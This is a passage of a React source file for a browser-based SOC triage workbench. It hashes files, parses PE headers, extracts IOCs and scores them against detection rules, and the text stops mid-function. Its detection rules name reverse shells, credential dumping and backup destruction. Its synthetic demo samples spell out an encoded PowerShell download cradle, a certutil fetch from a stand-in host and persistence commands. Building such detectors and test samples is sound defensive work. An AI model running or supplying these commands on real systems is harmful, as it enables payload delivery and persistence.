import { useState, useEffect, useRef, useMemo } from 'react';
import axios from 'axios';

/* ──────────────────────────────────────────────────────────────
   ThreatLens SOC Workbench — front end only.
   • Offline mode (default): every analysis runs in the browser.
     File hashing, entropy, PE parsing, strings and IOC extraction are real.
     IP reputation is SIMULATED (deterministic fake data) so you can test the UI.
   • Live mode (Settings): auth, IP lookups and server scans call your backend:
       POST {API}/api/auth/register { name, email, password }  -> { token, user:{id,name,email} }
       POST {API}/api/auth/login    { email, password }        -> { token, user:{id,name,email} }
       POST {API}/api/auth/logout   (optional, best effort)
       (all later requests send  Authorization: Bearer <token>; a 401 signs the user out)
       POST {API}/api/analyze/ip    { ipAddress, analystNote }
       POST {API}/api/analyze/file  multipart field "sample"
       GET  {API}/api/analyze/history
   ────────────────────────────────────────────────────────────── */

const DEFAULT_API = import.meta.env.VITE_API_URL || 'http://localhost:5000';
const LS = { settings: 'tl.settings', users: 'tl.users', session: 'tl.session' };
const vaultKey = (uid) => `tl.vault.${uid}`;
const MAX_BYTES = 64 * 1024 * 1024;

const loadLS = (k, fallback) => {
  try { const v = localStorage.getItem(k); return v ? JSON.parse(v) : fallback; } catch { return fallback; }
};
const saveLS = (k, v) => { try { localStorage.setItem(k, JSON.stringify(v)); } catch { /* quota */ } };

/* ───────────── small helpers ───────────── */
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const hex2 = (n) => n.toString(16).padStart(2, '0');
const fmtSize = (n) => (n < 1024 ? `${n} B` : n < 1048576 ? `${(n / 1024).toFixed(1)} KB` : `${(n / 1048576).toFixed(2)} MB`);
const fmtTime = (t) => new Date(t).toLocaleString();
const uniq = (a) => [...new Set(a)];
const defang = (s) => s.replace(/^h(tt)p/i, 'hxxp').replace(/\./g, '[.]').replace(/@/g, '[@]');

function download(name, text, type = 'text/plain') {
  const url = URL.createObjectURL(new Blob([text], { type: `${type};charset=utf-8` }));
  const a = document.createElement('a');
  a.href = url; a.download = name; a.click();
  URL.revokeObjectURL(url);
}
const csvCell = (v) => `"${String(v ?? '').replace(/"/g, '""')}"`;

/* ───────────── hashing ───────────── */
async function digest(algo, buf) {
  try {
    if (!crypto?.subtle) return 'unavailable (needs HTTPS or localhost)';
    const h = await crypto.subtle.digest(algo, buf);
    return Array.from(new Uint8Array(h), hex2).join('');
  } catch { return 'unavailable'; }
}

function md5(bytes) {
  const K = new Uint32Array(64);
  for (let i = 0; i < 64; i++) K[i] = Math.floor(Math.abs(Math.sin(i + 1)) * 4294967296) >>> 0;
  const S = [7, 12, 17, 22, 5, 9, 14, 20, 4, 11, 16, 23, 6, 10, 15, 21];
  let a0 = 0x67452301, b0 = 0xefcdab89, c0 = 0x98badcfe, d0 = 0x10325476;
  const M = new Uint32Array(16);
  const block = (buf, off) => {
    for (let j = 0; j < 16; j++) {
      const p = off + j * 4;
      M[j] = buf[p] | (buf[p + 1] << 8) | (buf[p + 2] << 16) | (buf[p + 3] << 24);
    }
    let A = a0, B = b0, C = c0, D = d0;
    for (let i = 0; i < 64; i++) {
      let F, g;
      if (i < 16) { F = (B & C) | (~B & D); g = i; }
      else if (i < 32) { F = (D & B) | (~D & C); g = (5 * i + 1) % 16; }
      else if (i < 48) { F = B ^ C ^ D; g = (3 * i + 5) % 16; }
      else { F = C ^ (B | ~D); g = (7 * i) % 16; }
      F = (F + A + K[i] + M[g]) >>> 0;
      A = D; D = C; C = B;
      const s = S[(i >> 4) * 4 + (i & 3)];
      B = (B + ((F << s) | (F >>> (32 - s)))) >>> 0;
    }
    a0 = (a0 + A) >>> 0; b0 = (b0 + B) >>> 0; c0 = (c0 + C) >>> 0; d0 = (d0 + D) >>> 0;
  };
  const len = bytes.length;
  const full = len >> 6;
  for (let k = 0; k < full; k++) block(bytes, k * 64);
  const rem = len & 63;
  const tail = new Uint8Array(rem < 56 ? 64 : 128);
  tail.set(bytes.subarray(len - rem));
  tail[rem] = 0x80;
  const bits = len * 8;
  const dv = new DataView(tail.buffer);
  dv.setUint32(tail.length - 8, bits >>> 0, true);
  dv.setUint32(tail.length - 4, Math.floor(bits / 4294967296), true);
  for (let o = 0; o < tail.length; o += 64) block(tail, o);
  const out = new Uint8Array(16);
  const ov = new DataView(out.buffer);
  [a0, b0, c0, d0].forEach((v, i) => ov.setUint32(i * 4, v, true));
  return Array.from(out, hex2).join('');
}

/* ───────────── entropy ───────────── */
function shannon(b, start = 0, end = b.length) {
  const n = end - start;
  if (n <= 0) return 0;
  const c = new Uint32Array(256);
  for (let i = start; i < end; i++) c[b[i]]++;
  let h = 0;
  for (let i = 0; i < 256; i++) if (c[i]) { const p = c[i] / n; h -= p * Math.log2(p); }
  return h;
}
const entColor = (e) => (e <= 3 ? '#1f6f5a' : e <= 5 ? '#3aa57f' : e <= 6.5 ? '#e0b441' : e <= 7.2 ? '#e8873f' : '#ef5d5d');

/* ───────────── file type detection ───────────── */
const SIGS = [
  { id: 'pe', label: 'Windows executable (PE)', sig: [0x4d, 0x5a], exts: ['exe', 'dll', 'sys', 'scr', 'ocx', 'cpl', 'drv', 'efi', 'com'] },
  { id: 'elf', label: 'Linux executable (ELF)', sig: [0x7f, 0x45, 0x4c, 0x46], exts: ['elf', 'so', 'o', 'bin', 'out', 'ko', ''] },
  { id: 'macho', label: 'Mach-O executable', sig: [0xcf, 0xfa, 0xed, 0xfe], exts: ['dylib', 'bundle', 'o', ''] },
  { id: 'class', label: 'Java class / Mach-O universal', sig: [0xca, 0xfe, 0xba, 0xbe], exts: ['class', 'dylib', ''] },
  { id: 'pdf', label: 'PDF document', sig: [0x25, 0x50, 0x44, 0x46], exts: ['pdf'] },
  { id: 'zip', label: 'ZIP / Office Open XML / JAR', sig: [0x50, 0x4b, 0x03, 0x04], exts: ['zip', 'docx', 'xlsx', 'pptx', 'docm', 'xlsm', 'jar', 'apk', 'odt', 'ods', 'xpi', 'epub', 'vsix', 'nupkg'], compressed: true },
  { id: 'ole', label: 'OLE2 container (legacy Office / MSI)', sig: [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], exts: ['doc', 'xls', 'ppt', 'msi', 'msg', 'dot', 'xlt'] },
  { id: 'rar', label: 'RAR archive', sig: [0x52, 0x61, 0x72, 0x21], exts: ['rar'], compressed: true },
  { id: '7z', label: '7-Zip archive', sig: [0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c], exts: ['7z'], compressed: true },
  { id: 'gz', label: 'GZIP archive', sig: [0x1f, 0x8b], exts: ['gz', 'tgz'], compressed: true },
  { id: 'png', label: 'PNG image', sig: [0x89, 0x50, 0x4e, 0x47], exts: ['png'], compressed: true },
  { id: 'jpg', label: 'JPEG image', sig: [0xff, 0xd8, 0xff], exts: ['jpg', 'jpeg'], compressed: true },
  { id: 'gif', label: 'GIF image', sig: [0x47, 0x49, 0x46, 0x38], exts: ['gif'], compressed: true },
  { id: 'rtf', label: 'Rich text document', sig: [0x7b, 0x5c, 0x72, 0x74, 0x66], exts: ['rtf', 'doc'] },
  { id: 'lnk', label: 'Windows shortcut (LNK)', sig: [0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0], exts: ['lnk'] },
  { id: 'shebang', label: 'Script with shebang', sig: [0x23, 0x21], exts: ['sh', 'bash', 'py', 'pl', 'rb', ''] }
];
const BIN_EXTS = ['exe', 'dll', 'pdf', 'png', 'jpg', 'jpeg', 'gif', 'zip', 'docx', 'xlsx', 'pptx', 'rar', '7z'];
const DOUBLE_EXT = /\.(pdf|docx?|xlsx?|pptx?|jpe?g|png|txt|zip|rtf)\.(exe|scr|com|bat|cmd|js|jse|vbs|vbe|ps1|lnk|hta)$/i;

function detectType(b) {
  for (const s of SIGS) if (s.sig.every((v, i) => b[i] === v)) return s;
  const n = Math.min(b.length, 4096);
  let printable = 0, zeros = 0;
  for (let i = 0; i < n; i++) {
    const c = b[i];
    if (c === 0) zeros++;
    if ((c >= 32 && c <= 126) || c === 9 || c === 10 || c === 13) printable++;
  }
  if (n && zeros === 0 && printable / n > 0.92) return { id: 'text', label: 'Text / script', exts: null };
  return { id: 'unknown', label: 'Unknown binary data', exts: null };
}

/* ───────────── PE parser (headers + sections) ───────────── */
const MACHINES = { 0x14c: 'x86 (i386)', 0x8664: 'x64 (AMD64)', 0x1c0: 'ARM', 0xaa64: 'ARM64' };
const SUBSYS = { 1: 'Native', 2: 'Windows GUI', 3: 'Windows console', 9: 'Windows CE', 10: 'EFI application' };
const PACKER_SECTIONS = /^(upx\d|\.aspack|\.adata|\.themida|\.vmp\d|\.petite|\.mpress\d|\.nsp\d|\.enigma\d)/i;

function parsePE(b) {
  if (b.length < 0x40) return null;
  const dv = new DataView(b.buffer, b.byteOffset, b.byteLength);
  const lfa = dv.getUint32(0x3c, true);
  if (lfa < 0x40 || lfa + 24 > b.length || dv.getUint32(lfa, true) !== 0x4550) return null;
  const machine = dv.getUint16(lfa + 4, true);
  const nsec = dv.getUint16(lfa + 6, true);
  const ts = dv.getUint32(lfa + 8, true);
  const optSize = dv.getUint16(lfa + 20, true);
  const chars = dv.getUint16(lfa + 22, true);
  const opt = lfa + 24;
  const magic = opt + 2 <= b.length ? dv.getUint16(opt, true) : 0;
  const entry = opt + 20 <= b.length ? dv.getUint32(opt + 16, true) : 0;
  const subsystem = opt + 70 <= b.length ? dv.getUint16(opt + 68, true) : 0;
  const sections = [];
  let p = opt + optSize, maxEnd = 0;
  for (let i = 0; i < Math.min(nsec, 96); i++, p += 40) {
    if (p + 40 > b.length) break;
    let name = '';
    for (let k = 0; k < 8; k++) { const c = b[p + k]; if (!c) break; name += String.fromCharCode(c); }
    const vsize = dv.getUint32(p + 8, true);
    const rawSize = dv.getUint32(p + 16, true);
    const rawPtr = dv.getUint32(p + 20, true);
    const ch = dv.getUint32(p + 36, true);
    const end = Math.min(rawPtr + rawSize, b.length);
    maxEnd = Math.max(maxEnd, rawPtr + rawSize);
    sections.push({
      name, vsize, rawSize, rawPtr,
      entropy: rawPtr < b.length && rawSize > 0 ? shannon(b, rawPtr, end) : 0,
      read: !!(ch & 0x40000000), write: !!(ch & 0x80000000), exec: !!(ch & 0x20000000)
    });
  }
  return {
    machine: MACHINES[machine] || `0x${machine.toString(16)}`,
    format: magic === 0x20b ? 'PE32+' : magic === 0x10b ? 'PE32' : 'unknown',
    isDll: !!(chars & 0x2000),
    subsystem: SUBSYS[subsystem] || `${subsystem}`,
    timestamp: ts ? new Date(ts * 1000).toISOString() : 'not set',
    entryPoint: `0x${entry.toString(16)}`,
    sections,
    overlay: maxEnd && maxEnd < b.length ? b.length - maxEnd : 0
  };
}

/* ───────────── strings + IOC extraction ───────────── */
function extractStrings(b, max = 4000, limit = 8 * 1024 * 1024) {
  const out = [];
  const n = Math.min(b.length, limit);
  let start = -1;
  for (let i = 0; i <= n && out.length < max; i++) {
    const c = i < n ? b[i] : 0;
    if (c >= 32 && c <= 126) { if (start < 0) start = i; }
    else {
      if (start >= 0 && i - start >= 5) out.push({ off: start, enc: 'ascii', text: String.fromCharCode.apply(null, b.subarray(start, Math.min(i, start + 400))) });
      start = -1;
    }
  }
  for (const align of [0, 1]) {
    let s = -1, chars = [];
    for (let i = align; i + 1 <= n && out.length < max * 1.5; i += 2) {
      const lo = b[i], hi = i + 1 < n ? b[i + 1] : 1;
      if (hi === 0 && lo >= 32 && lo <= 126) { if (s < 0) s = i; if (chars.length < 400) chars.push(lo); }
      else {
        if (s >= 0 && chars.length >= 5) out.push({ off: s, enc: 'utf16', text: String.fromCharCode.apply(null, chars) });
        s = -1; chars = [];
      }
    }
  }
  return out;
}

const IP_G = /\b(?:(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\.){3}(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\b/g;
const V4 = /^(?:(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)\.){3}(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)$/;
const URL_G = /\bhttps?:\/\/[^\s"'<>)\]\\]+/gi;
const DOMAIN_G = /\b(?:[a-z0-9-]{2,63}\.)+(?:com|net|org|io|ru|cn|xyz|top|info|biz|co|me|cc|tk|onion|site|online|club|dev|app)\b/gi;
const EMAIL_G = /\b[\w.+-]+@[\w-]+\.[\w.-]+\b/g;
const REG_G = /\b(?:HKEY_[A-Z_]+|HKLM|HKCU)\\[^\s"'<>]+/g;
const PATH_G = /\b[A-Za-z]:\\[^\s"'<>|*?]{3,}/g;
const B64_G = /[A-Za-z0-9+/]{40,}={0,2}/g;

const isIp = (s) => V4.test(s) || (s.includes(':') && /^[0-9a-f:.]{2,45}$/i.test(s) && (s.match(/:/g) || []).length >= 2);
function ipScope(ip) {
  if (ip.includes(':')) {
    const l = ip.toLowerCase();
    if (l === '::1' || l.startsWith('fe80') || l.startsWith('fc') || l.startsWith('fd')) return 'private';
    return l.startsWith('2001:db8') ? 'documentation' : 'public';
  }
  const [a, b] = ip.split('.').map(Number);
  if (a === 10 || a === 127 || a === 0 || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168) || (a === 169 && b === 254) || (a === 100 && b >= 64 && b <= 127)) return 'private';
  if (ip.startsWith('192.0.2.') || ip.startsWith('198.51.100.') || ip.startsWith('203.0.113.')) return 'documentation';
  return 'public';
}

function tryDecodeB64(s) {
  try {
    const bin = atob(s);
    const arr = Uint8Array.from(bin, (c) => c.charCodeAt(0));
    const text = arr.length > 4 && arr[1] === 0 && arr[3] === 0 ? new TextDecoder('utf-16le').decode(arr) : new TextDecoder('latin1').decode(arr);
    const ok = [...text].filter((ch) => ch >= ' ' && ch <= '~').length / Math.max(text.length, 1);
    return ok > 0.9 ? text.slice(0, 400) : null;
  } catch { return null; }
}

/* ───────────── detection rules ───────────── */
const RULES = [
  { id: 'eicar', w: 30, sev: 'medium', title: 'EICAR antivirus test string', re: /EICAR-STANDARD-ANTIVIRUS-TEST-FILE/, mitre: '', note: 'Industry-standard test signature. Harmless, but any scanner should flag it.' },
  { id: 'ps-enc', w: 25, sev: 'high', title: 'Encoded PowerShell command', re: /powershell.*\s-(?:e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{20,}/i, mitre: 'T1059.001' },
  { id: 'ps-hidden', w: 12, sev: 'medium', title: 'Hidden window execution', re: /-(?:w|windowstyle)\s+hidden/i, mitre: 'T1564.003' },
  { id: 'ps-cradle', w: 14, sev: 'medium', title: 'Download cradle', re: /(Net\.WebClient|DownloadString|DownloadFile|Invoke-WebRequest|Invoke-Expression|\bIEX\b)/i, mitre: 'T1105' },
  { id: 'inject', w: 25, sev: 'high', title: 'Process injection APIs', re: /(VirtualAllocEx|WriteProcessMemory|CreateRemoteThread|NtUnmapViewOfSection|QueueUserAPC|SetThreadContext)/, mitre: 'T1055' },
  { id: 'memprot', w: 5, sev: 'low', title: 'Memory protection APIs', re: /\b(VirtualProtect|VirtualAlloc)\b/, mitre: 'T1055' },
  { id: 'antidebug', w: 8, sev: 'low', title: 'Anti-debugging checks', re: /(IsDebuggerPresent|CheckRemoteDebuggerPresent|NtQueryInformationProcess)/, mitre: 'T1622' },
  { id: 'lolbin', w: 14, sev: 'medium', title: 'Living-off-the-land binary use', re: /(certutil.*-(?:urlcache|decode)|bitsadmin.*\/transfer|\bmshta\b|regsvr32.*\/i:|rundll32.*javascript|wmic.*process call create)/i, mitre: 'T1218' },
  { id: 'persist', w: 14, sev: 'medium', title: 'Persistence mechanism', re: /(schtasks.*\/create|reg\s+add.*\\Run\b|CurrentVersion\\Run)/i, mitre: 'T1053 / T1547' },
  { id: 'ransom', w: 25, sev: 'high', title: 'Backup and recovery destruction', re: /(vssadmin.*delete\s+shadows|bcdedit.*recoveryenabled\s+no|wbadmin\s+delete)/i, mitre: 'T1490' },
  { id: 'keylog', w: 12, sev: 'medium', title: 'Keystroke capture APIs', re: /(GetAsyncKeyState|SetWindowsHookEx)/, mitre: 'T1056.001' },
  { id: 'cred', w: 20, sev: 'high', title: 'Credential dumping references', re: /(mimikatz|sekurlsa|lsass\.exe)/i, mitre: 'T1003' },
  { id: 'c2cfg', w: 12, sev: 'medium', title: 'Embedded C2 configuration', re: /\b(?:C2|C&C)[_-]?(?:SERVER|HOST|URL|IP)?\s*[=:]/i, mitre: 'T1071' },
  { id: 'revshell', w: 25, sev: 'high', title: 'Reverse shell pattern', re: /(bash\s+-i\s*>&|\bnc(?:at)?\s+-e\b|\/bin\/(?:ba)?sh\s+-i)/, mitre: 'T1059.004' },
  { id: 'macro', w: 12, sev: 'medium', title: 'Auto-executing macro markers', re: /(AutoOpen|Auto_Open|Document_Open|WScript\.Shell)/, mitre: 'T1204.002' },
  { id: 'tor', w: 10, sev: 'medium', title: 'Tor hidden service address', re: /\b[a-z2-7]{16,56}\.onion\b/i, mitre: 'T1090.003' },
  { id: 'dos', w: 0, sev: 'info', title: 'DOS stub text present', re: /This program cannot be run in DOS mode/, mitre: '' }
];

/* ───────────── file analysis pipeline ───────────── */
async function analyzeFile(file) {
  if (file.size > MAX_BYTES) throw new Error(`This file is ${fmtSize(file.size)}. In-browser analysis is limited to ${fmtSize(MAX_BYTES)}.`);
  const buf = await file.arrayBuffer();
  const bytes = new Uint8Array(buf);
  const [sha256, sha1] = await Promise.all([digest('SHA-256', buf), digest('SHA-1', buf)]);
  const hashes = { md5: md5(bytes), sha1, sha256 };

  const det = detectType(bytes);
  const ext = (file.name.includes('.') ? file.name.split('.').pop() : '').toLowerCase();
  const mismatch = det.exts ? !det.exts.includes(ext) : det.id === 'text' && BIN_EXTS.includes(ext);
  const doubleExt = DOUBLE_EXT.test(file.name);

  const entropy = shannon(bytes);
  const blockSize = Math.max(64, Math.ceil(bytes.length / 64));
  const blocks = [];
  for (let o = 0; o < bytes.length; o += blockSize) blocks.push(shannon(bytes, o, Math.min(o + blockSize, bytes.length)));

  const pe = det.id === 'pe' ? parsePE(bytes) : null;

  const strs = extractStrings(bytes);
  const decoded = [];
  for (const s of strs) {
    if (decoded.length >= 20) break;
    for (const m of s.text.match(B64_G) || []) {
      const t = tryDecodeB64(m);
      if (t) decoded.push({ off: s.off, enc: 'decoded', text: t, from: m.slice(0, 24) + '…' });
    }
  }
  const entries = [...strs, ...decoded];
  const where = (val) => entries.find((e) => e.text.includes(val))?.off ?? null;
  const all = entries.map((e) => e.text).join('\n');
  const grab = (re) => uniq(all.match(re) || []);

  const ips = grab(IP_G).filter((ip) => ip !== '0.0.0.0' && ip !== '255.255.255.255' && !ip.startsWith('0.'));
  const urls = grab(URL_G);
  const urlHosts = urls.join(' ');
  const iocs = {
    ips: ips.slice(0, 60).map((v) => ({ v, scope: ipScope(v), off: where(v) })),
    urls: urls.slice(0, 60).map((v) => ({ v, off: where(v) })),
    domains: grab(DOMAIN_G).filter((dm) => !urlHosts.includes(dm) && !/^\d/.test(dm)).slice(0, 60).map((v) => ({ v, off: where(v) })),
    emails: grab(EMAIL_G).slice(0, 40).map((v) => ({ v, off: where(v) })),
    registry: grab(REG_G).slice(0, 40).map((v) => ({ v, off: where(v) })),
    paths: grab(PATH_G).slice(0, 40).map((v) => ({ v, off: where(v) })),
    decoded: decoded.slice(0, 10).map((e) => ({ v: e.text, from: e.from, off: e.off }))
  };

  const findings = [];
  const add = (f) => findings.push(f);
  for (const r of RULES) {
    const hit = entries.find((e) => r.re.test(e.text));
    if (hit) add({ sev: r.sev, w: r.w, title: r.title, mitre: r.mitre, detail: r.note || '', evidence: hit.text.slice(0, 160), off: hit.off, decoded: hit.enc === 'decoded' });
  }
  if (mismatch) add({ sev: 'high', w: 20, title: 'Extension does not match content', detail: `Named “.${ext || '(none)'}” but the content is ${det.label}.`, mitre: 'T1036.007' });
  if (doubleExt) add({ sev: 'medium', w: 15, title: 'Double file extension', detail: 'A document-style extension hides an executable one.', mitre: 'T1036.007' });
  if (!det.compressed && det.id !== 'text' && entropy > 7.2) add({ sev: 'medium', w: pe ? 20 : 15, title: 'High overall entropy', detail: `${entropy.toFixed(2)} / 8.0. Often packed, encrypted or compressed content.`, mitre: 'T1027.002' });
  if (pe) {
    const wx = pe.sections.filter((s) => s.write && s.exec).map((s) => s.name);
    if (wx.length) add({ sev: 'high', w: 15, title: 'Writable and executable section', detail: `Sections: ${wx.join(', ')}. Typical of self-modifying or unpacking code.`, mitre: 'T1027.002' });
    const pk = pe.sections.filter((s) => PACKER_SECTIONS.test(s.name)).map((s) => s.name);
    if (pk.length) add({ sev: 'medium', w: 15, title: 'Packer section names', detail: `Sections: ${pk.join(', ')}.`, mitre: 'T1027.002' });
    const hi = pe.sections.filter((s) => s.entropy > 7.2 && s.rawSize > 512).map((s) => s.name);
    if (hi.length) add({ sev: 'medium', w: 10, title: 'High-entropy section', detail: `Sections: ${hi.join(', ')}.`, mitre: 'T1027' });
  }
  if (iocs.ips.some((i) => i.scope !== 'private')) add({ sev: 'low', w: 5, title: 'Embedded public IP addresses', detail: `${iocs.ips.filter((i) => i.scope !== 'private').length} address(es) found in strings.`, mitre: 'T1071' });
  if (iocs.urls.length) add({ sev: 'low', w: 5, title: 'Embedded URLs', detail: `${iocs.urls.length} URL(s) found in strings.`, mitre: 'T1105' });
  findings.sort((a, b) => b.w - a.w);

  const score = Math.min(100, findings.reduce((s, f) => s + f.w, 0));
  const verdict = score >= 60 ? 'Malicious' : score >= 25 ? 'Suspicious' : 'Low Risk';

  return {
    bytes,
    report: {
      id: 'f:' + (sha256.length === 64 ? sha256 : String(Date.now())),
      kind: 'file', ts: Date.now(),
      fileName: file.name, size: file.size, ext, mimeType: file.type || 'application/octet-stream',
      detected: { id: det.id, label: det.label },
      magicHex: Array.from(bytes.subarray(0, 8), hex2).join(' ').toUpperCase(),
      extensionMismatch: mismatch, doubleExtension: doubleExt,
      hashes, entropy, entropyBlocks: blocks, blockSize,
      pe, strings: strs.slice(0, 600), stringCount: strs.length, iocs, findings, score, verdict, note: ''
    }
  };
}

/* ───────────── demo samples (synthetic, harmless) ───────────── */
const b64utf16 = (s) => {
  const u = new Uint8Array(s.length * 2);
  for (let i = 0; i < s.length; i++) { u[i * 2] = s.charCodeAt(i) & 255; u[i * 2 + 1] = s.charCodeAt(i) >> 8; }
  let bin = ''; u.forEach((x) => { bin += String.fromCharCode(x); });
  return btoa(bin);
};
// assembled at runtime so this source file does not itself look like a test signature to AV tools
const EICAR = ['X5O!P%@AP[4\\PZX54(P^)7CC)7}$', 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!', '$H+H*'].join('');
const DEMO_B64 = () => b64utf16("IEX (New-Object Net.WebClient).DownloadString('http://payload.example.com/stage2.ps1')");

function rng(seed) {
  let a = seed;
  return () => {
    a |= 0; a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function buildDemoPE() {
  const b = new Uint8Array(0x1000);
  const dv = new DataView(b.buffer);
  b[0] = 0x4d; b[1] = 0x5a; dv.setUint32(0x3c, 0x80, true);
  const pe = 0x80;
  dv.setUint32(pe, 0x4550, true);
  dv.setUint16(pe + 4, 0x14c, true); dv.setUint16(pe + 6, 2, true);
  dv.setUint32(pe + 8, 0x5f3e2d10, true); dv.setUint16(pe + 20, 0xe0, true); dv.setUint16(pe + 22, 0x0102, true);
  const opt = pe + 24;
  dv.setUint16(opt, 0x10b, true); dv.setUint32(opt + 16, 0x1000, true); dv.setUint16(opt + 68, 2, true);
  let sp = opt + 0xe0;
  const sec = (name, vs, raw, ptr, ch) => {
    for (let i = 0; i < name.length; i++) b[sp + i] = name.charCodeAt(i);
    dv.setUint32(sp + 8, vs, true); dv.setUint32(sp + 16, raw, true); dv.setUint32(sp + 20, ptr, true); dv.setUint32(sp + 36, ch, true);
    sp += 40;
  };
  sec('.text', 0x400, 0x400, 0x400, 0x60000020);
  sec('UPX1', 0x800, 0x800, 0x800, 0xe0000020);
  const txt = new TextEncoder().encode([
    'This program cannot be run in DOS mode.', 'KERNEL32.dll', 'VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread', 'IsDebuggerPresent',
    `powershell.exe -NoP -W Hidden -enc ${DEMO_B64()}`,
    'C2_SERVER=203.0.113.45', 'BACKUP_C2=198.51.100.23', 'http://update-check.example.com/payload.bin',
    'cmd.exe /c schtasks /create /sc minute /mo 5 /tn Updater /tr C:\\Users\\Public\\upd.exe', EICAR
  ].join('\n'));
  b.set(txt.subarray(0, 0x3f0), 0x400);
  const r = rng(1337);
  for (let i = 0x800; i < 0x1000; i++) b[i] = Math.floor(r() * 256);
  return b;
}
const buildDemoScript = () => [
  '@echo off',
  `powershell.exe -NoP -WindowStyle Hidden -enc ${DEMO_B64()}`,
  'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d C:\\Users\\Public\\upd.js',
  'certutil -urlcache -f http://cdn.example.net/a.bin C:\\Users\\Public\\a.bin',
  'set C2_HOST=198.51.100.23', 'ping 192.168.1.10', 'contact: helpdesk@example.org'
].join('\n');

/* ───────────── IP intelligence (simulated or live) ───────────── */
function fnv(str) { let h = 2166136261; for (let i = 0; i < str.length; i++) { h ^= str.charCodeAt(i); h = Math.imul(h, 16777619); } return h >>> 0; }
const KNOWN_GOOD = { '8.8.8.8': ['US', 'Google LLC', 'Public DNS'], '8.8.4.4': ['US', 'Google LLC', 'Public DNS'], '1.1.1.1': ['AU', 'Cloudflare, Inc.', 'Public DNS'], '9.9.9.9': ['US', 'Quad9', 'Public DNS'] };
const COUNTRIES = ['US', 'DE', 'NL', 'RU', 'CN', 'BR', 'IN', 'FR', 'GB', 'SG', 'KR', 'VN'];
const ISPS = ['Hetzner Online GmbH', 'DigitalOcean, LLC', 'OVH SAS', 'Tencent Cloud', 'Contabo GmbH', 'Alibaba Cloud', 'M247 Europe', 'Choopa, LLC', 'Telefonica Brasil'];
const USAGE = ['Data Center / Web Hosting', 'Commercial', 'Fixed Line ISP', 'Content Delivery Network', 'Mobile ISP'];
const CATS = ['SSH brute force', 'Port scan', 'Web application attack', 'Phishing host', 'Malware command and control', 'Spam source', 'Credential stuffing', 'DDoS participant'];

const verdictFor = (score) => (score >= 75 ? 'Malicious' : score >= 25 ? 'Suspicious' : 'Low Risk');

function mockIp(ip, note) {
  const r = rng(fnv(ip));
  const scope = ipScope(ip);
  const base = { kind: 'ip', id: 'i:' + ip, ts: Date.now(), ipAddress: ip, analystNote: note, simulated: true, scope };
  if (scope === 'private') return { ...base, verdict: 'Internal', abuseConfidenceScore: 0, totalReports: 0, countryCode: '—', isp: 'Private network', usageType: 'Reserved / internal', isTor: false, vtMaliciousCount: 0, categories: [], lastReportedAt: null };
  if (KNOWN_GOOD[ip]) { const [c, i, u] = KNOWN_GOOD[ip]; return { ...base, verdict: 'Low Risk', abuseConfidenceScore: 0, totalReports: 0, countryCode: c, isp: i, usageType: u, isTor: false, vtMaliciousCount: 0, categories: [], lastReportedAt: null }; }
  const score = r() < 0.3 ? Math.floor(r() * 20) : Math.floor(25 + r() * 75);
  const nCats = score >= 75 ? 3 : score >= 25 ? 2 : 0;
  const cats = uniq(Array.from({ length: nCats }, () => CATS[Math.floor(r() * CATS.length)]));
  return {
    ...base, verdict: verdictFor(score), abuseConfidenceScore: score,
    totalReports: Math.floor((score / 100) * (20 + r() * 400)),
    countryCode: COUNTRIES[Math.floor(r() * COUNTRIES.length)], isp: ISPS[Math.floor(r() * ISPS.length)], usageType: USAGE[Math.floor(r() * USAGE.length)],
    isTor: r() < 0.08 && score > 40, vtMaliciousCount: Math.round(score / 9 + r() * 3),
    categories: cats, lastReportedAt: Date.now() - Math.floor(r() * 14 * 86400000)
  };
}

async function lookupIp(ip, note, settings) {
  if (settings.mode === 'live') {
    const res = await axios.post(`${settings.apiUrl}/api/analyze/ip`, { ipAddress: ip, analystNote: note }, { timeout: 25000 });
    const d = res.data || {};
    return { kind: 'ip', id: 'i:' + ip, ts: Date.now(), ipAddress: ip, analystNote: note, simulated: false, scope: ipScope(ip), categories: [], lastReportedAt: null, abuseConfidenceScore: 0, totalReports: 0, countryCode: '—', isp: '—', usageType: '—', isTor: false, vtMaliciousCount: 0, verdict: 'Low Risk', ...d };
  }
  await sleep(300 + (fnv(ip) % 400));
  return mockIp(ip, note);
}

/* ───────────── authentication ───────────── */
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
const toHex = (buf) => Array.from(new Uint8Array(buf), hex2).join('');
const newSalt = () => toHex(crypto.getRandomValues(new Uint8Array(16)));
async function hashPassword(pw, saltHex) {
  if (!crypto?.subtle) throw new Error('Secure password hashing needs HTTPS or localhost.');
  const salt = Uint8Array.from(saltHex.match(/../g), (h) => parseInt(h, 16));
  const key = await crypto.subtle.importKey('raw', new TextEncoder().encode(pw), 'PBKDF2', false, ['deriveBits']);
  return toHex(await crypto.subtle.deriveBits({ name: 'PBKDF2', salt, iterations: 150000, hash: 'SHA-256' }, key, 256));
}
const pwStrength = (pw) => {
  let s = 0;
  if (pw.length >= 8) s++;
  if (pw.length >= 12) s++;
  if (/[a-z]/.test(pw) && /[A-Z]/.test(pw)) s++;
  if (/\d/.test(pw)) s++;
  if (/[^A-Za-z0-9]/.test(pw)) s++;
  return Math.min(4, s);
};
const STRENGTH = ['Too weak', 'Weak', 'Fair', 'Good', 'Strong'];
const STRENGTH_COLOR = ['var(--red)', 'var(--red)', 'var(--amb)', 'var(--grn)', 'var(--grn)'];

const loadSession = () => {
  try { const v = sessionStorage.getItem(LS.session) || localStorage.getItem(LS.session); return v ? JSON.parse(v) : null; } catch { return null; }
};
const storeSession = (s, remember) => {
  try {
    localStorage.removeItem(LS.session); sessionStorage.removeItem(LS.session);
